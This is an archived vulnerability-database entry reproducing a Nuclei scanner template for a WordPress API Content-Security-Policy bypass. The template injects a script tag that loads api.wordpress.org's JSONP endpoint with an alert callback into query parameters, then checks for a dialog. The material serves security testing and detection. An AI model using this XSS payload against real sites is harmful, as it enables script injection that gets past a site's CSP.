---
title: 'wordpress-api-csp-bypass: Content-Security-Policy Bypass - WordPress API'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wordpress-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/hoYIOxZa4EY1S9OdWCqaxFUSH4-5_FXen3Gro7eHhAUoJiLrxNKDmT9X9hQAjBVse08zuMKtTOlB-AHpOFN2l2_XfuQ8K48gPSg9R3q-BT0MlFSNZNYH1G2S
references:
- https://pwn.ai/blog/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution
- https://octagon.net/blog/2022/05/29/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/bug-bytes/bug-bytes-172-pre-hijacking-accounts-csp-bypass-using-wordpress-unusual-ssrf-phishing-chain
- https://latesthackingnews.com/2022/06/06/researcher-discloses-a-wordpress-csp-bypass-publicly-after-not-hearing-from-the-publishers/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://stackoverflow.com/questions/60525478/bypass-csp-rules-with-iframe-in-wordpress
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
---

# wordpress-api-csp-bypass: Content-Security-Policy Bypass - WordPress API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hoYIOxZa4EY1S9OdWCqaxFUSH4-5_FXen3Gro7eHhAUoJiLrxNKDmT9X9hQAjBVse08zuMKtTOlB-AHpOFN2l2_XfuQ8K48gPSg9R3q-BT0MlFSNZNYH1G2S) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: wordpress-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - WordPress API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,wordpress-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "wordpress.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: wordpress_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.wordpress.org/stats/plugin/1.0/?slug=x&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "wordpress_api_csp_xss == true"
# digest: 4b0a00483046022100aea49a44760de99c5a17bef43956d0f9cad424abe060ec01f3d381cc192c135a022100a84f626f6f34950186d52af44d44afd5b788d5d81dce1d19d32b1acd3b517952:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-api-csp-bypass-content-security-policy-bypass-wordpress-api.yaml`](../../pocs/2025/2025_wordpress-api-csp-bypass-content-security-policy-bypass-wordpress-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wordpress-api-csp-bypass.yaml
- https://pwn.ai/blog/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution
- https://octagon.net/blog/2022/05/29/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/bug-bytes/bug-bytes-172-pre-hijacking-accounts-csp-bypass-using-wordpress-unusual-ssrf-phishing-chain
- https://latesthackingnews.com/2022/06/06/researcher-discloses-a-wordpress-csp-bypass-publicly-after-not-hearing-from-the-publishers/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://stackoverflow.com/questions/60525478/bypass-csp-rules-with-iframe-in-wordpress
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
